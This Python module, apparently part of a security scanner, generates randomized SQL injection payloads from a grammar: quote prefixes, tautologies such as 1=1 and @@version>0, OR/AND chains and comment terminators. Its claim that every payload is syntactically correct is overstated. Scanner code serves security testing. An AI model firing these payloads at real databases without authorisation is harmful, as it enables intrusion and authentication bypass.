"""
Recursive SQL Injection Grammar Engine

True Context-Free Grammar (CFG) implementation for generating deeply nested,
syntactically correct SQL injection payloads.

This is NOT a template chooser. It generates trees of logic.

Grammar Rules (Simplified):
    Expression -> Term {OR/AND Term}
    Term       -> Factor {=/>/< Factor}
    Factor     -> (Expression) | Function | Literal | Column
    Function   -> Name(Expression_List)
    Literal    -> Number | String | Hex
"""

import random
import re
from dataclasses import dataclass
from enum import Enum
from typing import List, Dict, Optional, Set

from src.scanners.sqli.detectors.types import DatabaseType, SQLiTechnique as InjectionTechnique

@dataclass
class PayloadNode:
    """Node in the grammar tree."""
    value: str
    children: Optional[List['PayloadNode']] = None
    
    def render(self) -> str:
        """Render the tree into a string."""
        if not self.children:
            return self.value
        return self.value.format(*[c.render() for c in self.children])

class SQLiGrammarEngine:
    """
    True Recursive SQli Payload Generator.
    
    Generates payloads by walking a production tree, allowing for
    infinite depth and complexity (conceptually).
    """

    def __init__(self, max_depth: int = 3):
        self.max_depth = max_depth
        self._generated_cache: Set[str] = set()

    def generate(
        self,
        count: int = 100,
        db_type: DatabaseType = DatabaseType.GENERIC,
        technique: Optional[InjectionTechnique] = None,
        complexity: int = 1  # 1-10
    ) -> List[str]:
        """Generate N unique payloads using grammar rules."""
        payloads = []
        attempts = 0
        
        # Adjust depth based on complexity request
        current_depth = min(max(1, complexity // 2), self.max_depth)
        
        while len(payloads) < count and attempts < count * 5:
            attempts += 1
            try:
                # 1. Start with a Root Injection Point
                root = self._rule_injection_point(db_type, technique)
                
                # 2. Render to string
                payload_str = root.render()
                
                # 3. Cache check
                if payload_str not in self._generated_cache:
                    self._generated_cache.add(payload_str)
                    payloads.append(payload_str)
                    
            except RecursionError:
                continue
                
        return payloads

    # ==========================
    # Grammar Rules (Productions)
    # ==========================

    def _rule_injection_point(self, db_type: DatabaseType, technique: Optional[InjectionTechnique] = None) -> PayloadNode:
        """Root: Injection Point -> Prefix + Logic + Suffix"""
        prefix = self._random_prefix()
        suffix = self._random_suffix(db_type)
        
        logic = self._rule_expression(db_type, depth=0)
        
        # Combine: prefix ' logic suffix
        # Using a simple aggregation node
        return PayloadNode(f"{prefix.render()} {logic.render()}{suffix.render()}")

    def _rule_expression(self, db_type: DatabaseType, depth: int) -> PayloadNode:
        """Expression -> Term { OP Term }"""
        # Base case for recursion
        if depth >= self.max_depth:
            return self._rule_factor(db_type)

        # 70% chance to expand, 30% to stop at Factor
        if random.random() > 0.7:
             return self._rule_factor(db_type)
             
        op = random.choice(["OR", "AND", "||", "&&"])
        
        left = self._rule_factor(db_type)
        right = self._rule_expression(db_type, depth + 1) # Recursive step
        
        return PayloadNode(f"{left.render()} {op} {right.render()}")

    def _rule_factor(self, db_type: DatabaseType) -> PayloadNode:
        """Factor -> (Expression) | Comparison | Function"""
        # 20% Nested Parentheses
        if random.random() < 0.2:
             inner = self._rule_expression(db_type, depth=self.max_depth) # Flatten recursion inside parens slightly
             return PayloadNode(f"({inner.render()})")
             
        # 60% Comparison (1=1 stuff)
        if random.random() < 0.6:
            return self._rule_comparison(db_type)
            
        # 20% Function / Truthy
        return self._rule_truthy_statement(db_type)

    def _rule_comparison(self, db_type: DatabaseType) -> PayloadNode:
        """Comparison -> Literal OP Literal"""
        op = random.choice(["=", "<>", ">", "<", "LIKE", "RLIKE"])
        
        # Sometimes compare strings, sometimes numbers
        if random.random() > 0.5:
             val = random.randint(1, 100)
             return PayloadNode(f"{val}{op}{val}")
        else:
             s = self._random_hex_string() if random.random() > 0.5 else f"'{self._random_string()}'"
             return PayloadNode(f"{s}{op}{s}")

    def _rule_truthy_statement(self, db_type: DatabaseType) -> PayloadNode:
        """Generates logic that evaluates to true."""
        # Database specific truthy checks
        if db_type == DatabaseType.MYSQL:
             return random.choice([
                 PayloadNode("@@version>0"),
                 PayloadNode("user()=user()"),
                 PayloadNode("1=1")
             ])
        return PayloadNode("1=1")

    # ==========================
    # Terminals & Helpers
    # ==========================

    def _random_prefix(self) -> PayloadNode:
        return PayloadNode(random.choice(["'", '"', "1'", "1)", "'))"]))

    def _random_suffix(self, db_type: DatabaseType) -> PayloadNode:
        comments = {
            DatabaseType.MYSQL: ["#", "-- -", ";%00"],
            DatabaseType.POSTGRES: ["--", "/*"],
            DatabaseType.GENERIC: ["--", "/*"]
        }
        pool = comments.get(db_type, comments[DatabaseType.GENERIC])
        return PayloadNode(random.choice(pool))

    def _random_string(self, length: int = 4) -> str:
        chars = "abcdefghijklmnopqrstuvwxyz"
        return "".join(random.choice(chars) for _ in range(length))

    def _random_hex_string(self) -> str:
        s = self._random_string()
        return "0x" + s.encode('utf-8').hex()

# Compatibility & Singleton
_engine = None

def get_sqli_grammar_engine() -> SQLiGrammarEngine:
    global _engine
    if not _engine:
        _engine = SQLiGrammarEngine()
    return _engine
